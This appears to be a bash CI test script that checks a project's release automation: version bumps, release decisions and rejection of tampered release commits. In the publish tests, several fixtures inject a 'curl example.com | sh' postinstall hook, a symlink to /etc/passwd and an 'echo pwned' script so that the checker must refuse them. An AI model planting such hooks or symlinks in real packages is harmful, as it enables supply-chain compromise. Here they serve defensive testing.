#!/usr/bin/env bash
# Called by scripts/ci-lint.sh: runs scripts/next-version.sh, scripts/release-decision.sh and
# the publish step of scripts/release-pr.sh (with scripts/check-release-commit.sh) in
# throwaway git repositories, with a stand-in for gh, one case for each changelog, push and
# release commit they must handle.
set -euo pipefail
cd "$(dirname "$0")/.."
root=$PWD
work=$(mktemp -d)
trap 'rm -rf "$work"' EXIT
export GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1
export GIT_AUTHOR_NAME=test GIT_AUTHOR_EMAIL=test@example.com GIT_COMMITTER_NAME=test GIT_COMMITTER_EMAIL=test@example.com
failures=0
mkdir -p "$work/bin" "$work/stub"
cat > "$work/bin/gh" <<'STUB'
#!/usr/bin/env bash
set -euo pipefail
input='[]'
if [[ "$1" == api ]]; then
  case "$2" in
    */commits/*/pulls) input=$(<"$STUB_DIR/pulls.json") ;;
    *pulls\?*) input=$(<"$STUB_DIR/closed.json") ;;
    *) input=$(<"$STUB_DIR/commit.json") ;;
  esac
fi
filter=.
while (( $# )); do
  if [[ "$1" == --jq ]]; then filter=$2; shift; fi
  shift
done
jq -r "$filter" <<<"$input"
STUB
chmod +x "$work/bin/gh"
export PATH="$work/bin:$PATH" STUB_DIR=$work/stub RELEASE_LOOKUP_DELAYS=''
printf '[]' > "$work/stub/closed.json"
expect() {
  if [[ "$2" == "$3" ]]; then
    printf 'ok   %s\n' "$1"
  else
    printf 'FAIL %s: expected %q, got %q\n' "$1" "$2" "$3" >&2
    failures=$((failures + 1))
  fi
}
set_version() { printf '[workspace]\nmembers = []\n\n[workspace.package]\nversion = "%s"\n' "$2" > "$1/Cargo.toml"; }
set_protocol() {
  printf 'pub const VERSION: u32 = %s;\n' "$2" > "$1/crates/kumoba-protocol/src/lib.rs"
  [[ -z "${3:-}" ]] || seq -f 'pub const LINE_%g: u32 = 0;' "$3" >> "$1/crates/kumoba-protocol/src/lib.rs"
}
set_unreleased() {
  printf '# Changelog\n\n## [Unreleased]\n%b\n## [0.13.0] - 2026-12-01\n\n### Added\n\n- An older entry.\n\n[Unreleased]: https://github.com/Parassharmaa/kumoba/compare/v0.13.0...HEAD\n[0.13.0]: https://github.com/Parassharmaa/kumoba/compare/v0.12.0...v0.13.0\n' "$2" > "$1/CHANGELOG.md"
}
new_repo() {
  local dir=$work/$1
  rm -rf "$dir"
  mkdir -p "$dir/scripts" "$dir/crates/kumoba-protocol/src"
  git init -q -b main "$dir"
  for script in version next-version release-decision release-pr prepare-release release-notes release-edits check-release-commit; do
    cp "$root/scripts/$script.sh" "$dir/scripts/"
  done
  set_version "$dir" "$2"
  set_protocol "$dir" 3
  set_unreleased "$dir" ''
  git -C "$dir" add -A
  git -C "$dir" commit -qm base
  git -C "$dir" tag -a "v$2" -m "v$2"
}
next_version() {
  local dir=$work/next out status=0
  new_repo next "${5:-0.13.0}"
  set_unreleased "$dir" "$3"
  [[ -z "${4:-}" ]] || set_protocol "$dir" "$4" "${6:-}"
  git -C "$dir" commit -qam change --allow-empty
  out=$(bash "$dir/scripts/next-version.sh" 2>/dev/null) || status=$?
  expect "next-version: $1" "$2" "$out exit $status"
}

next_version 'empty Unreleased' ' exit 3' ''
next_version 'blank lines only' ' exit 3' '\n\n\n'
next_version 'empty headings' ' exit 3' '\n### Added\n\n### Fixed\n'
next_version 'Fixed only' '0.13.1 exit 0' '\n### Fixed\n\n- A fix.\n'
next_version 'Fixed and Security' '0.13.1 exit 0' '\n### Fixed\n\n- A fix.\n\n### Security\n\n- A hardening.\n'
next_version 'Added' '0.14.0 exit 0' '\n### Added\n\n- A feature.\n'
next_version 'Changed after Fixed' '0.14.0 exit 0' '\n### Fixed\n\n- A fix.\n\n### Changed\n\n- A change.\n'
next_version 'Removed' '0.14.0 exit 0' '\n### Removed\n\n- A removal.\n'
next_version 'Deprecated' '0.14.0 exit 0' '\n### Deprecated\n\n- A deprecation.\n'
next_version 'upgrade notes before any heading' '0.14.0 exit 0' '\nUpgrade notes: rebuild images.\n\n### Fixed\n\n- A fix.\n'
next_version 'unknown heading' '0.14.0 exit 0' '\n### Performance\n\n- Faster.\n'
next_version 'empty Added heading with a fix' '0.13.1 exit 0' '\n### Added\n\n### Fixed\n\n- A fix.\n'
next_version 'new protocol version with a fix' '0.14.0 exit 0' '\n### Fixed\n\n- A fix.\n' 4
next_version 'new protocol version, empty Unreleased' ' exit 3' '' 4
next_version 'new protocol version in a large diff' '0.14.0 exit 0' '\n### Fixed\n\n- A fix.\n' 4 0.13.0 50000
next_version 'patch after 1.2.3' '1.2.4 exit 0' '\n### Fixed\n\n- A fix.\n' '' 1.2.3
next_version 'minor after 1.2.3' '1.3.0 exit 0' '\n### Added\n\n- A feature.\n' '' 1.2.3

new_repo main 0.13.0
main=$work/main
git -C "$main" commit -q --allow-empty -m 'unrelated change'
set_version "$main" 0.14.0
git -C "$main" commit -qam 'Release v0.14.0'
git -C "$main" commit -q --allow-empty -m 'merged during the release'
printf '[workspace]\nmembers = []\n' > "$main/Cargo.toml"
git -C "$main" commit -qam 'lose the version'
{ read -r tagged; read -r unrelated; read -r release; read -r later; read -r broken; } < <(git -C "$main" rev-list --reverse HEAD)
git -C "$main" checkout -q -b more "$unrelated"
set_version "$main" 0.14.0
printf 'more\n' > "$main/notes.txt"
git -C "$main" add -A
git -C "$main" commit -qm 'Release v0.14.0 and more'
more=$(git -C "$main" rev-parse HEAD)
git -C "$main" checkout -q main
git clone -q --bare "$main" "$work/origin.git"
git -C "$work/origin.git" config uploadpack.allowAnySHA1InWant true
git clone -q --depth 1 "file://$work/origin.git" "$work/ci"
merged_pr() {
  printf '[{"number":7,"merged_at":%s,"base":{"ref":"main","repo":{"full_name":"Parassharmaa/kumoba"}},"head":{"ref":"%s","sha":"0123abc","repo":{"full_name":"%s"}},"user":{"login":"%s"}}]' \
    "${4:-\"2026-12-02T00:00:00Z\"}" "${1:-release/next}" "${2:-Parassharmaa/kumoba}" "${3:-github-actions[bot]}" > "$work/stub/pulls.json"
  printf '{"parents":[{"sha":"%s"}]}' "${5:-$unrelated}" > "$work/stub/commit.json"
}
decision() {
  local out status=0
  git -C "$work/ci" fetch -q --depth 1 origin "$3"
  git -C "$work/ci" checkout -q --detach "$3"
  out=$(cd "$work/ci" && GITHUB_EVENT_NAME=$4 GITHUB_REF_TYPE=$5 GITHUB_REF_NAME=$6 GITHUB_SHA=$3 GITHUB_REPOSITORY=Parassharmaa/kumoba BEFORE=${7:-} \
    bash scripts/release-decision.sh 2>/dev/null) || status=$?
  expect "release-decision: $1" "$2" "$(tr '\n' ' ' <<<"$out")exit $status"
}
no='release=false build=false tag= exit 0'
merged_pr
decision 'manual run' 'release=false build=true tag= exit 0' "$release" workflow_dispatch branch main
decision 'tag push' 'release=true build=true tag=v0.14.0 exit 0' "$release" push tag v0.14.0
decision 'merge to main of a tagged version' "$no" "$unrelated" push branch main "$tagged"
decision 'merge of the release pull request' 'release=true build=true tag=v0.14.0 exit 0' "$release" push branch main "$unrelated"
decision 'merge during the release' "$no" "$later" push branch main "$release"
decision 'push without a previous commit' "$no" "$release" push branch main 0000000000000000000000000000000000000000
decision 'no workspace version' ' exit 2' "$broken" push branch main "$later"
merged_pr release/next Parassharmaa/kumoba 'github-actions[bot]' '"2026-12-02T00:00:00Z"' "$tagged"
decision 'release pull request built on an older main' "$no" "$release" push branch main "$unrelated"
printf '[]' > "$work/stub/pulls.json"
decision 'version changed without a pull request' "$no" "$release" push branch main "$unrelated"
merged_pr release/next someone/kumoba
decision 'release/next from a fork' "$no" "$release" push branch main "$unrelated"
merged_pr release/other
decision 'pull request from another branch' "$no" "$release" push branch main "$unrelated"
merged_pr release/next Parassharmaa/kumoba someone
decision 'release/next opened by a person' "$no" "$release" push branch main "$unrelated"
merged_pr release/next Parassharmaa/kumoba 'github-actions[bot]' null
decision 'release pull request not merged' "$no" "$release" push branch main "$unrelated"
merged_pr
decision 'version change with other files' "$no" "$more" push branch main "$unrelated"
printf '[]' > "$work/stub/pulls.json"
printf '[{"number":7,"merge_commit_sha":"%s","merged_at":"2026-12-02T00:00:00Z","base":{"ref":"main","repo":{"full_name":"Parassharmaa/kumoba"}},"head":{"ref":"release/next","sha":"0123abc","repo":{"full_name":"Parassharmaa/kumoba"}},"user":{"login":"github-actions[bot]"}}]' "$release" > "$work/stub/closed.json"
decision 'merge found among closed release pull requests' 'release=true build=true tag=v0.14.0 exit 0' "$release" push branch main "$unrelated"
decision 'closed release pull request of another merge' "$no" "$later" push branch main "$unrelated"
printf '[]' > "$work/stub/closed.json"
merged_pr
git -C "$work/origin.git" tag -a v0.14.0 -m v0.14.0 "$release"
decision 'main push next to a pushed tag' "$no" "$release" push branch main "$unrelated"

new_repo pub 0.13.0
pub=$work/pub
mkdir -p "$pub/crates/kumobad" "$pub/sdk/typescript/src/view" "$pub/crates/kumoba-view/viewer"
printf '[workspace]\nmembers = []\n\n[workspace.package]\nversion = "0.13.0"\n\n[workspace.dependencies]\nkumoba-protocol = { version = "0.13.0", path = "crates/kumoba-protocol" }\n' > "$pub/Cargo.toml"
printf '[package]\nname = "kumobad"\n\n[dependencies]\nkumoba = { version = "0.13.0", path = "../kumoba" }\n' > "$pub/crates/kumobad/Cargo.toml"
printf '{\n  "name": "kumoba",\n  "version": "0.13.0",\n  "scripts": {\n    "build": "tsc"\n  }\n}\n' > "$pub/sdk/typescript/package.json"
printf '{\n  "name": "kumoba",\n  "version": "0.13.0",\n  "lockfileVersion": 3,\n  "packages": {\n    "": {\n      "name": "kumoba",\n      "version": "0.13.0"\n    },\n    "node_modules/esbuild": {\n      "version": "0.13.0"\n    }\n  }\n}\n' > "$pub/sdk/typescript/package-lock.json"
printf '# This file is automatically @generated by Cargo.\nversion = 4\n\n[[package]]\nname = "hmac"\nversion = "0.13.0"\nsource = "registry+https://github.com/rust-lang/crates.io-index"\nchecksum = "00"\n\n[[package]]\nname = "kumoba"\nversion = "0.13.0"\ndependencies = [\n "hmac",\n]\n\n[[package]]\nname = "kumobad"\nversion = "0.13.0"\n' > "$pub/Cargo.lock"
printf 'export const CODEC = "a";\n' > "$pub/sdk/typescript/src/view/codec.ts"
printf 'view a\n' > "$pub/crates/kumoba-view/viewer/view.js"
set_unreleased "$pub" '\n### Fixed\n\n- A fix.\n'
git -C "$pub" add -A
git -C "$pub" commit -qm 'before the release'
base=$(git -C "$pub" rev-parse HEAD)
release_commit() {
  local version=${3:-$1}
  (cd "$pub" && bash scripts/release-edits.sh "$version" v0.13.0 2026-12-02)
  V=$version perl -0pi -e 's/(name = "kumobad?"\nversion = )"[^"]+"/$1"$ENV{V}"/g' "$pub/Cargo.lock"
  jq --arg v "$version" '.version = $v | .packages[""].version = $v' "$pub/sdk/typescript/package-lock.json" > "$work/lock.json"
  mv "$work/lock.json" "$pub/sdk/typescript/package-lock.json"
  printf 'export const CODEC = "b";\n' > "$pub/sdk/typescript/src/view/codec.ts"
  git -C "$pub" commit -qam "Release v${2:-$1}"
}
amend() { git -C "$pub" add -A && git -C "$pub" commit -q --amend --no-edit; }
bundle() {
  git -C "$pub" bundle create -q "$work/$1.bundle" "$base..HEAD"
  git -C "$pub" reset -q --hard "$base"
}
publish() {
  local out status=0 reason
  out=$(cd "$pub" && DRY_RUN=true bash scripts/release-pr.sh publish "$3" "$work/$4.bundle" '' false 2>&1) || status=$?
  grep -q '^dry run, skipped: git push' <<<"$out" && status="$status pushed"
  reason=$(grep -oE 'exactly one parent|is not titled|has no "## \[[0-9.]+\]|only edits of regular files|which a release does not|changes [^ ]+ beyond' <<<"$out" | head -n 1 || true)
  status="$status${reason:+ $reason}"
  expect "release-pr publish: $1" "$2" "$status"
}
release_commit 0.13.1 && bundle good
release_commit 0.13.1 && printf 'pub const VERSION: u32 = 9;\n' > "$pub/crates/kumoba-protocol/src/lib.rs" && amend && bundle code
release_commit 0.13.1 && printf 'echo pwned\n' > "$pub/scripts/next-version.sh" && amend && bundle script
release_commit 0.13.1 && perl -0pi -e 's/(\[workspace\.package\]\nversion = )"0.13.1"/$1"0.13.2"/' "$pub/Cargo.toml" && amend && bundle cargo-toml
release_commit 0.13.1 0.13.1 0.13.2 && bundle wrong-version
release_commit 0.13.1 && git -C "$pub" commit -q --allow-empty -m 'Release v0.13.1' && bundle two-commits
release_commit 0.13.1 && perl -pi -e 's/^(    "build": "tsc")$/    "postinstall": "curl example.com | sh",\n$1/' "$pub/sdk/typescript/package.json" && amend && bundle postinstall
release_commit 0.13.1 && rm "$pub/crates/kumoba-view/viewer/view.js" && ln -s ../../../../etc/passwd "$pub/crates/kumoba-view/viewer/view.js" && amend && bundle symlink
release_commit 0.13.1 && chmod 755 "$pub/Cargo.toml" && amend && bundle mode
release_commit 0.13.1 && git -C "$pub" rm -q sdk/typescript/src/view/codec.ts && amend && bundle deleted
release_commit 0.13.1 && perl -0pi -e 's/(name = "hmac"\nversion = )"0.13.0"/$1"0.13.9"/' "$pub/Cargo.lock" && amend && bundle cargo-lock
release_commit 0.13.1 && jq '.packages["node_modules/esbuild"].version = "0.13.9"' "$pub/sdk/typescript/package-lock.json" > "$work/lock.json" && mv "$work/lock.json" "$pub/sdk/typescript/package-lock.json" && amend && bundle npm-lock
release_commit 0.13.1 && printf -- '- An extra line.\n' >> "$pub/CHANGELOG.md" && amend && bundle changelog
git -C "$pub" checkout -q -b side "$base" && git -C "$pub" commit -q --allow-empty -m side && git -C "$pub" checkout -q main
release_commit 0.13.1 && git -C "$pub" merge -q --no-ff side -m 'Release v0.13.1' && bundle merge
publish 'release commit on main' '0 pushed' 0.13.1 good
publish 'release commit that changes code' '1 which a release does not' 0.13.1 code
publish 'release commit that changes a script' '1 only edits of regular files' 0.13.1 script
publish 'version other than the commit sets' '1 has no "## [0.13.1]' 0.13.1 wrong-version
publish 'other workspace version in Cargo.toml' '1 changes Cargo.toml beyond' 0.13.1 cargo-toml
publish 'version other than the subject' '1 is not titled' 0.13.2 good
publish 'two commits' '1 exactly one parent' 0.13.1 two-commits
publish 'postinstall script added' '1 changes sdk/typescript/package.json beyond' 0.13.1 postinstall
publish 'symlink' '1 only edits of regular files' 0.13.1 symlink
publish 'mode change' '1 only edits of regular files' 0.13.1 mode
publish 'deleted file' '1 only edits of regular files' 0.13.1 deleted
publish 'dependency version in Cargo.lock' '1 changes Cargo.lock beyond' 0.13.1 cargo-lock
publish 'dependency version in package-lock.json' '1 changes package-lock.json beyond' 0.13.1 npm-lock
publish 'extra changelog line' '1 changes CHANGELOG.md beyond' 0.13.1 changelog
publish 'merge commit' '1 exactly one parent' 0.13.1 merge
git -C "$pub" commit -q --allow-empty -m 'main moved on'
publish 'release commit on an older main' '1 exactly one parent' 0.13.1 good

(( failures == 0 )) || { echo "$failures release script cases failed" >&2; exit 1; }
